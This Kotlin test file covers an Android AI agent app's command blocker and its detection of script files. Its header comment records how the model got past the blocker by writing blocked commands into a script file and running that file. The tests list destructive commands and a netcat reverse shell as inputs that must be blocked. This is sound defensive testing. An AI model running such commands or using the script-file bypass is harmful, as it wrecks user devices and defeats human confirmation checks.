package io.github.aixtin.nyral

import org.junit.Assert.assertEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import androidx.test.core.app.ApplicationProvider
import android.app.Application
import org.junit.rules.TemporaryFolder
import java.io.File
import io.github.aixtin.nyral.memory.count
import io.github.aixtin.nyral.tools.ScriptEngine
import io.github.aixtin.nyral.tools.ScriptRefs

/**
 * 脚本文件洞(2026-12-21): 模型把被拦命令写进 py.sh 再 sh py.sh 就绕过去了,
 * 确认框也只看见文件名。这组测认形态、连内容一起拦、确认框亮内容、
 * 以及 Termux 正常写法放宽后真危险还拦不拦得住。
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [31], qualifiers = "zh")
class ScriptRefsTest {
    private val ctx: Application get() = ApplicationProvider.getApplicationContext()
    @get:Rule val tmp = TemporaryFolder()

    private fun paths(s: String) = ScriptRefs.referencedPaths(s)

    @Test fun commonExecutionFormsAreRecognized() {
        assertEquals(listOf("/a/py.sh"), paths("sh /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("bash -x /a/py.sh arg1"))
        assertEquals(listOf("/a/py.sh"), paths("bash -- /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths(". /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("source /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("/a/py.sh"))
        assertEquals(listOf("/a/t.py"), paths("python3 /a/t.py"))
        assertEquals(listOf("/a/t.py"), paths("python3.14 -u /a/t.py"))
        assertEquals(listOf("/a/t.js"), paths("node /a/t.js"))
        assertEquals(listOf("/a/py.sh"), paths("sh < /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("exec sh /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("env FOO=1 sh /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("timeout 5 sh /a/py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("su -c 'sh /a/py.sh'"))
        assertEquals(listOf("/a/py.sh"), paths("bash -lc \"sh /a/py.sh\""))
        assertEquals(listOf("/a/py.sh"), paths("echo hi; sh /a/py.sh 2>&1 | head"))
    }

    @Test fun cdAndVariablesResolve() {
        // cd 之后相对路径要拼目录, 不然会按工作目录找错文件、亮错内容给使用者
        assertEquals(listOf("/a/b/py.sh"), paths("cd /a/b && sh py.sh"))
        assertEquals(listOf("/a/b/py.sh"), paths("cd /a/b && ./py.sh"))
        assertEquals(listOf("/a/py.sh"), paths("F=/a/py.sh; sh \$F"))
        assertEquals(listOf("/a/py.sh"), paths("export F=/a/py.sh\nsh \${F}"))
    }

    @Test fun nonExecutionIsNotCollected() {
        // 只是看/写文件不是运行它, 确认框别乱亮一堆无关内容
        assertEquals(emptyList<String>(), paths("cat /a/py.sh"))
        assertEquals(emptyList<String>(), paths("ls /a; echo hi > /a/out.txt"))
        assertEquals(emptyList<String>(), paths("python3 -c 'print(1)'"))
        assertEquals(emptyList<String>(), paths("python3 -m pip list"))
        assertEquals(emptyList<String>(), paths("sh -c 'echo hi'"))
        assertEquals(emptyList<String>(), paths("# sh /a/py.sh\necho ok"))
    }

    @Test fun dangerousScriptFileIsBlockedOnBothBackends() {
        val f = File(tmp.root, "py.sh"); f.writeText("echo start\nrm -rf /\n")
        for (termux in listOf(false, true)) {
            val r = ScriptEngine.blockReasonAll("sh ${f.absolutePath}", termux)
            assertTrue("termux=$termux 应拦: $r", r != null && r.contains("py.sh"))
            // 拦截消息不许再教模型绕
            assertTrue(r!!.contains("不要换写法"))
        }
        // python 文件里藏的也一样
        val py = File(tmp.root, "t.py"); py.writeText("import os\nos.system('rm -rf /')\n")
        assertTrue(ScriptEngine.blockReasonAll("python3 ${py.absolutePath}", true) != null)
        // 脚本再跑脚本, 跟一层进去
        val outer = File(tmp.root, "outer.sh"); outer.writeText("sh ${f.absolutePath}\n")
        assertTrue(ScriptEngine.blockReasonAll("sh ${outer.absolutePath}", true) != null)
    }

    @Test fun cleanScriptFilePassesAndShows() {
        val f = File(tmp.root, "ok.sh"); f.writeText("echo hello\npython3 --version\n")
        assertNull(ScriptEngine.blockReasonAll("sh ${f.absolutePath}", true))
        val section = ScriptRefs.displaySection(ctx, ScriptRefs.collect("sh ${f.absolutePath}", true))
        assertTrue(section.contains("echo hello")); assertTrue(section.contains("ok.sh"))
    }

    @Test fun unreadableIsFlaggedNotHardBlocked() {
        // 现写现跑/私有目录都会读不到: 不硬拦, 但确认框必须说清内容没看过
        val cmd = "sh ${tmp.root.absolutePath}/not-there.sh"
        assertNull(ScriptEngine.blockReasonAll(cmd, true))
        val section = ScriptRefs.displaySection(ctx, ScriptRefs.collect(cmd, true))
        assertTrue(section.contains("内容没读到")); assertTrue(section.contains("没看过内容"))
        val home = ScriptRefs.displaySection(ctx, ScriptRefs.collect("sh ~/x.sh", true))
        assertTrue(home.contains("私有目录"))
    }

    @Test fun longScriptIsTruncatedWithTotal() {
        val f = File(tmp.root, "long.sh"); f.writeText("echo head\n" + "x".repeat(9000) + "\necho tail\n")
        val section = ScriptRefs.displaySection(ctx, ScriptRefs.collect("sh ${f.absolutePath}", true))
        assertTrue(section.contains("共")); assertTrue(section.contains("中间没亮"))
        assertTrue(section.contains("echo head")); assertTrue(section.contains("echo tail"))
    }

    @Test fun termuxNormalToolchainIsNotBlocked() {
        // 这几条是当天把模型逼去写 py.sh 绕路的正常写法, Termux 里必须能直白跑
        val ok = listOf(
            "echo \$(date +%s); n=\$(ls | wc -l); echo \$n",
            "printf '%s\\n' hello",
            "find . -name '*.log' | xargs grep -l error",
            "echo aGVsbG8= | base64 -d",
            "xxd -l 16 /storage/emulated/0/Download/Nyral_work/a.bin",
            "dd if=/dev/urandom of=/storage/emulated/0/Download/Nyral_work/r.bin bs=1024 count=4",
            "git -C /storage/emulated/0/Download/Nyral_work/repo status",
            "python3 -c \"print(sum(range(10)))\""
        )
        for (s in ok) assertNull("Termux 正常写法不应拦: $s -> ${ScriptEngine.blockReasonAll(s, true)}",
            ScriptEngine.blockReasonAll(s, true))
    }

    @Test fun termuxStillBlocksRealDangerAndDefaultStaysStrict() {
        val bad = listOf(
            "rm -rf /", "rm -rf --no-preserve-root /etc", "mkfs.ext4 /dev/block/x",
            "dd if=/dev/zero of=/dev/block/mmcblk0", "reboot", "nc -e 10.0.0.1 4444",
            "eval \$(cat x)", "chmod -R 777 /"
        )
        for (s in bad) assertTrue("Termux 真危险应拦: $s", ScriptEngine.blockReasonAll(s, true) != null)
        // 默认后端是 root 系统 shell, 构造面不放宽
        for (s in listOf("echo \$(date)", "printf 'x'", "find . | xargs ls"))
            assertTrue("默认后端应仍拦: $s", ScriptEngine.blockReasonAll(s, false) != null)
    }
}
